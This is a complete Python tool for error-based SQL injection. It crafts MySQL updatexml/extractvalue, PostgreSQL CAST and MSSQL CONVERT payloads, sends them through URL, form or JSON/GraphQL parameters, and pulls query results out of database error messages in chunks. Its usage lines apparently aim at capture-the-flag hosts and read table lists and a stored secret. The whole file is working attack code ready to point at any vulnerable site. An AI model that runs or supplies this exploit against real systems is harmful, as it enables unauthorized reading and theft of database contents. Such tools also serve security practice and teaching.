#!/usr/bin/env python3
"""Error-based SQLi extraction: make the DB quote your --query result inside its error message.

  mysql    (MySQL/MariaDB) updatexml/extractvalue -> "XPATH syntax error: '~<value>'"
           only ~32 chars per error, so the value is read 30 chars at a time.
  postgres CAST(x AS int)     -> 'invalid input syntax for type integer: "<value>"'
  mssql    CONVERT(int, x)    -> "Conversion failed when converting the nvarchar value '<value>' ..."

    python error_extract.py "http://sqli2.chal.deti:8031/search?q={}" --prefix "%' AND " \\
        --query "SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()"
    python error_extract.py "http://sqli2.chal.deti:8031/search?q={}" --prefix "%' AND " \\
        --query "SELECT secret FROM vault LIMIT 1"
    python error_extract.py "http://t/item?id={}" --prefix "1 AND " --query "SELECT database()"
    python error_extract.py "http://t/item?id={}" --prefix "x' OR " --suffix "--" --dbms postgres \\
        --query "SELECT string_agg(table_name,',') FROM information_schema.tables WHERE table_schema='public'"
    python error_extract.py "http://t/graphql" --prefix "x' OR " \\
        --json '{"query":"query($t:String!){search(term:$t){name}}","variables":{"t":"{}"}}' \\
        --query "SELECT secret FROM vault LIMIT 1"
"""
import argparse
import html
import json
import re
from urllib.parse import quote

import requests

# (expression around X, regex that captures the leaked value from the response)
DBMS = {
    "mysql": {
        "updatexml": ("updatexml(1,CONCAT(0x7e,{x},0x7e),1)", None),
        "extractvalue": ("extractvalue(1,CONCAT(0x7e,{x},0x7e))", None),
    },
    "postgres": ("1=CAST(({x}) AS int)", re.compile(r'integer: "(.*?)"', re.S)),
    "mssql": ("1=CONVERT(int,({x}))", re.compile(r"value '(.*?)' to data type", re.S)),
}


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("url", help="URL; put {} where the payload goes (unless --data/--json)")
    ap.add_argument("--data", help="form body with {} (POST)")
    ap.add_argument("--json", help="JSON body with {} inside a string (POST, e.g. GraphQL variables)")
    ap.add_argument("--prefix", default="' AND ", help="closes their string + AND (\"%%' AND \" for LIKE)")
    ap.add_argument("--suffix", default="-- -", help="comments out the rest of their query")
    ap.add_argument("--query", required=True, help="scalar subquery to read")
    ap.add_argument("--dbms", choices=list(DBMS), default="mysql")
    ap.add_argument("--func", choices=["updatexml", "extractvalue"], default="updatexml", help="mysql only")
    ap.add_argument("-c", "--cookie")
    ap.add_argument("-v", "--verbose", action="store_true", help="print each payload and response snippet")
    a = ap.parse_args()
    hdr = {"Cookie": a.cookie} if a.cookie else {}

    def send(payload):
        if a.verbose:
            print("[>]", payload)
        if a.json:
            r = requests.post(a.url, data=a.json.replace("{}", json.dumps(payload)[1:-1]), timeout=15,
                              headers={**hdr, "Content-Type": "application/json"})
        elif a.data:
            r = requests.post(a.url, data=a.data.replace("{}", quote(payload, safe="")), timeout=15,
                              headers={**hdr, "Content-Type": "application/x-www-form-urlencoded"})
        else:
            r = requests.get(a.url.replace("{}", quote(payload, safe="")), headers=hdr, timeout=15)
        body = html.unescape(r.text)
        if a.json:
            try:      # JSON responses escape quotes inside the error message
                body = html.unescape(json.dumps(r.json(), ensure_ascii=False).replace('\\"', '"'))
            except ValueError:
                pass
        if a.verbose:
            print("[<]", r.status_code, body[:300].replace("\n", " "))
        return body

    if a.dbms != "mysql":
        expr, rx = DBMS[a.dbms]
        body = send(f"{a.prefix}{expr.format(x=a.query)}{a.suffix}")
        m = rx.search(body)
        if not m:
            raise SystemExit("[!] no leaked value in the response (run with -v):\n" + body[:500])
        print(m.group(1))
        return

    expr = DBMS["mysql"][a.func][0]
    out, pos = "", 1
    while True:
        sub = f"SUBSTRING(({a.query}),{pos},30)"
        body = send(f"{a.prefix}{expr.format(x=sub)}{a.suffix}")
        m = re.search(r"~(.*?)~", body, re.S) or re.search(r"~([^'\"<]*)", body)
        if not m:
            if pos == 1:
                print("[!] no ~marker~ in the response. Check --prefix/--suffix (run with -v):\n",
                      body[:500])
            break
        chunk = m.group(1)
        if not chunk:
            break
        out += chunk
        print(out, flush=True)
        if len(chunk) < 30:
            break
        pos += 30
    print(out)


if __name__ == "__main__":
    main()
